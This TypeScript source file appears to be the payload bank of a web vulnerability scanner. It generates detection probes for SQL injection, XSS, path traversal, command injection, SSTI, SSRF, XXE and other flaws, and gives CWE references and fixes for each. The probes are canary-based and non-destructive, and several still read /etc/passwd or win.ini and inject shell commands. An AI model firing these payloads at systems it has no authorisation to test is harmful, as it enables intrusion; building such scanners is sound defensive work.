import { randomBytes } from "node:crypto";
import type { Severity } from "./types.js";

/**
 * Payload bank for the URL scanner: ~1100 concrete probe variants across 13 vulnerability
 * classes. Every probe is NON-DESTRUCTIVE and detection-oriented:
 *   - SQLi / NoSQLi: error or differential only, no data modification
 *   - XSS / SSRF / redirect / CRLF / host header: a unique token or canary is reflected or fetched
 *   - OS command: a computed token (echo/printf) must appear without the literal payload
 *   - SSTI: a computed product must appear without the literal expression
 *   - traversal / XXE: read-only file signatures (passwd / win.ini)
 *   - SSRF only targets the scanned site's own loopback, never third-party hosts
 * Note: the bank holds payload VARIANTS (encodings, depths, wrappers). The number of distinct
 * techniques is smaller; see attack-catalog.ts for the technique list.
 */

export type Category =
  | "sqli-error" | "sqli-boolean" | "sqli-header" | "xss-reflected" | "path-traversal"
  | "os-command" | "ssti" | "ssrf-loopback" | "open-redirect" | "nosql-operator"
  | "crlf-injection" | "xxe" | "host-header" | "default-credentials" | "unauth-admin";

export interface CategoryInfo { title: string; severity: Severity; cwe: string; fix: string }

export const CATEGORY_INFO: Record<Category, CategoryInfo> = {
  "default-credentials": { title: "Default or Weak Credentials Accepted", severity: "CRITICAL", cwe: "CWE-1392", fix: "Remove default accounts, enforce strong unique passwords, and add rate limiting and account lockout to the login endpoint." },
  "unauth-admin": { title: "Admin Area Reachable Without Authentication", severity: "CRITICAL", cwe: "CWE-306", fix: "Require authentication and an admin role check on every admin route and admin API." },
  "sqli-error": { title: "SQL Injection (error-based)", severity: "HIGH", cwe: "CWE-89", fix: "Use parameterized queries; never concatenate input into SQL; do not show database errors to users." },
  "sqli-boolean": { title: "SQL Injection (boolean-based)", severity: "HIGH", cwe: "CWE-89", fix: "Use parameterized queries; validate numeric input as numbers." },
  "sqli-header": { title: "SQL Injection via HTTP header", severity: "HIGH", cwe: "CWE-89", fix: "Never build SQL from User-Agent, Referer or X-Forwarded-For values." },
  "xss-reflected": { title: "Reflected Cross-Site Scripting (XSS)", severity: "HIGH", cwe: "CWE-79", fix: "HTML-encode user input in the output; set a Content-Security-Policy." },
  "path-traversal": { title: "Path Traversal / Arbitrary File Read", severity: "HIGH", cwe: "CWE-22", fix: "Resolve the path and check it stays inside the allowed directory; never pass raw input to file APIs." },
  "os-command": { title: "OS Command Injection", severity: "CRITICAL", cwe: "CWE-78", fix: "Do not use a shell; call execFile with an argument array and validate input against an allow-list." },
  "ssti": { title: "Server-Side Template Injection (SSTI)", severity: "CRITICAL", cwe: "CWE-1336", fix: "Never render user input as a template; pass it as data to a fixed template." },
  "ssrf-loopback": { title: "Server-Side Request Forgery (SSRF, loopback)", severity: "CRITICAL", cwe: "CWE-918", fix: "Allow-list outbound destinations; block loopback and private addresses; do not follow redirects." },
  "open-redirect": { title: "Open Redirect", severity: "MEDIUM", cwe: "CWE-601", fix: "Redirect only to relative paths or to an allow-list of hosts." },
  "nosql-operator": { title: "NoSQL Operator Injection", severity: "HIGH", cwe: "CWE-943", fix: "Reject object-valued input; cast request values to strings before building queries." },
  "crlf-injection": { title: "CRLF / HTTP Header Injection", severity: "MEDIUM", cwe: "CWE-113", fix: "Strip CR and LF characters from any value placed into a response header." },
  "xxe": { title: "XML External Entity (XXE)", severity: "HIGH", cwe: "CWE-611", fix: "Disable DTDs and external entity resolution in the XML parser." },
  "host-header": { title: "Host Header Injection", severity: "MEDIUM", cwe: "CWE-644", fix: "Build absolute URLs from a configured canonical host, not from the Host or X-Forwarded-Host header." },
};

export type Place = "param" | "param-key" | "header" | "xml";

export interface Probe {
  category: Category;
  place: Place;
  /** Parameter value, header value, or the full XML document (place "xml"). */
  value: string;
  /** Unique marker for this probe (lowercase alphanumeric). */
  token: string;
  /** Header name (place "header") or bracket key suffix such as "[$ne]" (place "param-key"). */
  name?: string;
  /** Expected computed output (ssti). */
  expect?: string;
  /** Boolean-based differential: baseline value, TRUE/FALSE values, and a second TRUE/FALSE pair that confirms it. */
  pair?: { base: string; t: string; f: string; altT: string; altF: string };
  /** External entity URI (xxe). */
  xmlUri?: string;
}

type Draft = Omit<Probe, "token"> & { token?: string };

const SQLI_BASES = ["'", "\"", "')", "\")", "'))", "\"))", "`", "'\"", "'--", "'#", "\"--", "';--", "' -- -", "'/**/", "%27", "%2527", "\\'", "''", "'||'", "' OR ''='", "1'", "1\"", "1')", "'%0a"];
const SQLI_PREFIXES = ["", "1", "-1", "0", "1)"];
// [TRUE, FALSE, second TRUE, second FALSE]: the second pair (same shape, other digits) confirms the first.
const BOOL_TEMPLATES: Array<[string, string, string, string]> = [
  [" AND 1=1", " AND 1=2", " AND 7=7", " AND 7=8"],
  [" AND 'a'='a", " AND 'a'='b", " AND 'x'='x", " AND 'x'='y"],
  ["' AND '1'='1", "' AND '1'='2", "' AND '7'='7", "' AND '7'='8"],
  ["\" AND \"1\"=\"1", "\" AND \"1\"=\"2", "\" AND \"7\"=\"7", "\" AND \"7\"=\"8"],
  [") AND (1=1", ") AND (1=2", ") AND (7=7", ") AND (7=8"],
  // No < or > here: shells treat them as redirections and produce differences that are not SQL.
  [" AND 2 IN (2)", " AND 2 IN (3)", " AND 7 IN (7)", " AND 7 IN (8)"],
  [" and 1=1--", " and 1=2--", " and 7=7--", " and 7=8--"],
  [" AND 1=1 -- -", " AND 1=2 -- -", " AND 7=7 -- -", " AND 7=8 -- -"],
  ["' OR '1'='1' -- -", "' OR '1'='2' -- -", "' OR '7'='7' -- -", "' OR '7'='8' -- -"],
];
const BOOL_PREFIXES = ["1", "-1", "0", "1'", "1\"", "1)"];
const XSS_TEMPLATES: Array<(t: string) => string> = [
  (t) => `<script>alert('${t}')</script>`,
  (t) => `<svg/onload=alert('${t}')>`,
  (t) => `<img src=x onerror=alert('${t}')>`,
  (t) => `<body onload=alert('${t}')>`,
  (t) => `<iframe src=javascript:alert('${t}')>`,
  (t) => `<details open ontoggle=alert('${t}')>`,
  (t) => `<video><source onerror=alert('${t}')>`,
  (t) => `<input autofocus onfocus=alert('${t}')>`,
  (t) => `<a href=javascript:alert('${t}')>x</a>`,
  (t) => `<SCRIPT>alert('${t}')</SCRIPT>`,
  (t) => `<scr<script>ipt>alert('${t}')</scr</script>ipt>`,
  (t) => `<img/src=x/onerror=alert('${t}')>`,
  (t) => `<svg><animate onbegin=alert('${t}') attributeName=x>`,
  (t) => `<object data=javascript:alert('${t}')>`,
];
const XSS_PREFIXES = ["", "\"", "'", ">", "</textarea>", "</title>", "\"><", "'><", "\"/>", "--!>", "%22>", "\\\""];
const TRAV_SEPS = ["../", "..\\", "%2e%2e%2f", "..%2f", "%2e%2e/", "....//", "....\\\\", "..%252f", "%252e%252e%252f", "%c0%ae%c0%ae/", "..%c0%af", "%2e%2e%5c"];
const TRAV_TARGETS = ["etc/passwd", "windows/win.ini", "Windows\\win.ini"];
const TRAV_ABSOLUTE = ["/etc/passwd", "file:///etc/passwd", "C:\\Windows\\win.ini", "file:///C:/Windows/win.ini", "%2fetc%2fpasswd", "/etc/passwd%00"];
// The token is split with a shell-specific joiner. POSIX shells drop '' and cmd drops ^, so the EXECUTED
// command prints the whole token, while a merely REFLECTED payload keeps the split form and never contains it.
const CMD_FORMS: Array<{ wrap: (x: string) => string; join: string }> = [
  { wrap: (x) => `;echo ${x}`, join: "''" },
  { wrap: (x) => `&& echo ${x}`, join: "''" },
  { wrap: (x) => `|| echo ${x}`, join: "''" },
  { wrap: (x) => `| echo ${x}`, join: "''" },
  { wrap: (x) => `\`echo ${x}\``, join: "''" },
  { wrap: (x) => `$(echo ${x})`, join: "''" },
  { wrap: (x) => `%0aecho ${x}`, join: "''" },
  { wrap: (x) => `\necho ${x}`, join: "''" },
  { wrap: (x) => `;printf ${x}`, join: "''" },
  { wrap: (x) => `$(printf ${x})`, join: "''" },
  { wrap: (x) => `& echo ${x}`, join: "^" },
  { wrap: (x) => `&& echo ${x}`, join: "^" },
  { wrap: (x) => `|| echo ${x}`, join: "^" },
  { wrap: (x) => `| echo ${x}`, join: "^" },
  { wrap: (x) => `%26%26echo%20${x}`, join: "^" },
  { wrap: (x) => `& echo%20${x}`, join: "^" },
];
const CMD_PREFIXES = ["1", "", "x", "127.0.0.1"];
const SSTI_SYNTAX: Array<(a: number, b: number) => string> = [
  (a, b) => `{{${a}*${b}}}`, (a, b) => `\${${a}*${b}}`, (a, b) => `<%= ${a}*${b} %>`, (a, b) => `#{${a}*${b}}`,
  (a, b) => `*{${a}*${b}}`, (a, b) => `{${a}*${b}}`, (a, b) => `@(${a}*${b})`,
];
const SSTI_PAIRS: Array<[number, number]> = [[7919, 31], [1234, 57], [3001, 71]];
const SSTI_PREFIXES = ["", "x", "'"];
const SSRF_HOSTS = ["127.0.0.1", "localhost", "0.0.0.0", "127.1", "2130706433", "0x7f000001", "0177.0.0.1", "[::1]", "[::ffff:127.0.0.1]", "127.000.000.001"];
const SSRF_SUFFIXES = ["/", "/?dh=1", "/#dh", "/./"];
const REDIRECT_VALUES = [
  "//dh-canary.invalid", "/\\dh-canary.invalid", "https://dh-canary.invalid", "//dh-canary.invalid/%2f..",
  "/%2f%2fdh-canary.invalid", "////dh-canary.invalid", "https:/\\dh-canary.invalid", "/%09/dh-canary.invalid",
  "@dh-canary.invalid", "http:%2f%2fdh-canary.invalid", "\\\\dh-canary.invalid", "/.dh-canary.invalid",
];
const NOSQL_OPS = ["[$ne]", "[$gt]", "[$regex]", "[$where]", "[$nin]", "[$exists]", "[$in]", "[$or]"];
const NOSQL_VALUES = ["null", "1", ".*", "true"];
const CRLF_FORMS: Array<(t: string) => string> = [
  (t) => `%0d%0aX-DH-${t}:1`, (t) => `%0aX-DH-${t}:1`, (t) => `%0d%0a%20X-DH-${t}:1`, (t) => `%0dX-DH-${t}:1`,
  (t) => `%E5%98%8A%E5%98%8DX-DH-${t}:1`, (t) => `%0d%0a%09X-DH-${t}:1`, (t) => `%23%0aX-DH-${t}:1`, (t) => `%0d%0aSet-Cookie:%20dh=${t}`,
];
const XXE_URIS = ["file:///etc/passwd", "file:///C:/Windows/win.ini", "file:///c:/windows/win.ini", "php://filter/convert.base64-encode/resource=/etc/passwd", "file:///etc/hosts"];
const XXE_DOCS: Array<(u: string) => string> = [
  (u) => `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "${u}">]><r><v>&x;</v></r>`,
  (u) => `<!DOCTYPE r [<!ENTITY x SYSTEM '${u}'>]><r><v>&x;</v></r>`,
  (u) => `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "${u}"> ]>\n<foo>&xxe;</foo>`,
];
const HEADER_SQLI_NAMES = ["User-Agent", "Referer", "X-Forwarded-For"];
const HOST_HEADER_NAMES = ["X-Forwarded-Host", "X-Host", "Forwarded"];

/** Build the full bank. `port` is the scanned site's port (used for loopback SSRF probes). */
export function buildBank(port: number): Probe[] {
  const seed = randomBytes(3).toString("hex");
  let n = 0;
  const out: Probe[] = [];
  const push = (d: Draft) => out.push({ ...d, token: d.token ?? `dh${seed}${(n++).toString(36)}` });

  // 1) SQL injection, error-based: quote/terminator variants after several numeric prefixes.
  for (const pre of SQLI_PREFIXES) for (const b of SQLI_BASES) push({ category: "sqli-error", place: "param", value: pre + b });

  // 2) SQL injection, boolean-based: TRUE/FALSE differential pairs.
  for (const pre of BOOL_PREFIXES) for (const [t, f, at, af] of BOOL_TEMPLATES) {
    push({ category: "sqli-boolean", place: "param", value: pre + t, pair: { base: pre, t: pre + t, f: pre + f, altT: pre + at, altF: pre + af } });
  }

  // 3) Reflected XSS: unique token inside each script-capable template, after several breakout prefixes.
  for (const pre of XSS_PREFIXES) for (const tpl of XSS_TEMPLATES) {
    const token = `dh${seed}${(n++).toString(36)}`;
    push({ category: "xss-reflected", place: "param", value: pre + tpl(token), token });
  }

  // 4) Path traversal: separators x depth x target, plus absolute forms.
  // Depth order is by how common each depth is in real layouts, so the first few probes hit the likeliest depths.
  for (const depth of [10, 8, 9, 7, 6, 5, 4, 3, 2, 1]) for (const target of TRAV_TARGETS) for (const sep of TRAV_SEPS) {
    push({ category: "path-traversal", place: "param", value: sep.repeat(depth) + target });
  }
  for (const v of TRAV_ABSOLUTE) push({ category: "path-traversal", place: "param", value: v });

  // 5) OS command injection: computed echo/printf token (must appear without the literal payload).
  for (const pre of CMD_PREFIXES) for (const form of CMD_FORMS) {
    const token = `dh${seed}${(n++).toString(36)}`;
    const split = `${token.slice(0, 4)}${form.join}${token.slice(4)}`;
    push({ category: "os-command", place: "param", value: pre + form.wrap(split), token });
  }

  // 6) SSTI: computed product of several expression syntaxes.
  for (const pre of SSTI_PREFIXES) for (const syn of SSTI_SYNTAX) for (const [a, b] of SSTI_PAIRS) {
    push({ category: "ssti", place: "param", value: pre + syn(a, b), expect: String(a * b) });
  }

  // 7) SSRF to the scanned site's own loopback (proof: same body as a direct GET /).
  for (const host of SSRF_HOSTS) for (const suf of SSRF_SUFFIXES) {
    push({ category: "ssrf-loopback", place: "param", value: `http://${host}:${port}${suf}` });
  }

  // 8) Open redirect: external-looking targets that must not be honoured (canary host is .invalid).
  for (const v of REDIRECT_VALUES) push({ category: "open-redirect", place: "param", value: v });

  // 9) NoSQL operator injection via bracket keys (GET only).
  for (const op of NOSQL_OPS) for (const v of NOSQL_VALUES) push({ category: "nosql-operator", place: "param-key", name: op, value: v });

  // 10) CRLF injection: a response header with the token must appear.
  for (const pre of ["", "x"]) for (const form of CRLF_FORMS) {
    const token = `dh${seed}${(n++).toString(36)}`;
    push({ category: "crlf-injection", place: "param", value: pre + form(token), token });
  }

  // 11) XXE: external entity read of passwd/win.ini/hosts, three document shapes (POST XML).
  for (const u of XXE_URIS) for (const doc of XXE_DOCS) push({ category: "xxe", place: "xml", value: doc(u), xmlUri: u });

  // 12) SQL injection via HTTP headers (per route).
  for (const name of HEADER_SQLI_NAMES) for (const pre of ["", "1"]) for (const b of SQLI_BASES) {
    push({ category: "sqli-header", place: "header", name, value: pre + b });
  }

  // 13) Host header injection (per route): a token host must be reflected in the body.
  for (const name of HOST_HEADER_NAMES) {
    const token = `dh${seed}${(n++).toString(36)}`;
    push({ category: "host-header", place: "header", name, value: `${token}.dh-canary.invalid`, token });
  }

  return out;
}

/** Number of probes the bank contains for a given port (cheap, for UI/reporting). */
export function bankSize(): number {
  return buildBank(80).length;
}
